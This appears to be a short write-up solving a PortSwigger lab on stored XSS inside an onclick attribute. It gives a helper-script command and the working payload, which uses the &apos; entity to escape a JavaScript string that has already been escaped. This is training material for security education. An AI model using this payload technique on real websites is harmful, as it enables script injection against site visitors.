# Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped

## Exploit

1. `python -m lib.xss.fire <lab-url> --param website --context onclick --form-view '/post?postId=1' --form-field name=clickme --form-field email=x@x.com --form-field comment=x --expect-attr 'a#author'`
2. The script posts a comment whose Website field is `https://x?&apos;-alert(1)-&apos;` (the `&apos;` is HTML-decoded inside the `onclick` attribute, breaking out of the escaped JS string); open the post page in the lab browser and click the comment author name to fire.
